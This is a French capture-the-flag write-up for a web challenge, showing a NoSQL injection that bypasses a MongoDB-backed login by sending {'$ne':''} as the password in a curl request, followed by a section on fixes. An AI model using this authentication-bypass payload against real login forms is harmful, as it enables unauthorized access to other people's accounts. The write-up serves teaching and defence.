# Maison Valcour, writeup

**Catégorie :** Web
**Points :** 100
**Auteur :** Loufa

## Résumé

Le formulaire de connexion envoie ses champs en JSON directement dans une requête de type MongoDB. En mettant un opérateur à la place du mot de passe, on se connecte au compte du dirigeant sans le connaître.

## Reconnaissance

La page `/contact` donne les adresses de l'équipe, dont `e.valcour@maison-valcour.ndh` pour le dirigeant. L'identifiant de connexion est la partie avant le `@`. Dans l'onglet Réseau, la connexion envoie :

```text
POST /api/connexion
{"identifiant":"e.valcour","mdp":"..."}
```

## Exploitation

Le serveur ne vérifie pas le type des valeurs reçues. On envoie un objet à la place du mot de passe :

```bash
curl -c jar -H 'Content-Type: application/json' \
     -d '{"identifiant":"e.valcour","mdp":{"$ne":""}}' \
     http://cible/api/connexion
```

La condition "mot de passe différent de vide" est vraie pour le compte du dirigeant. On ouvre `/intranet` avec le cookie reçu. La note "Coffre des recettes" contient le drapeau.

Si on met `{"$ne":""}` sur les deux champs, la requête renvoie le premier collaborateur de la liste, qui n'a rien d'intéressant. Il faut viser le bon identifiant.

## Le correctif

Vérifier que l'identifiant et le mot de passe sont des chaînes de caractères avant de construire la requête. Ne jamais stocker ni comparer des mots de passe en clair : utiliser bcrypt ou argon2. Utiliser des requêtes paramétrées ou une validation de schéma.

## Drapeau

`NDH{...}` (forme donnée à titre d'exemple seulement, jamais le vrai drapeau d'une instance)

## Outils utilisés

- Un navigateur avec ses outils de développement (ou Burp)
- curl
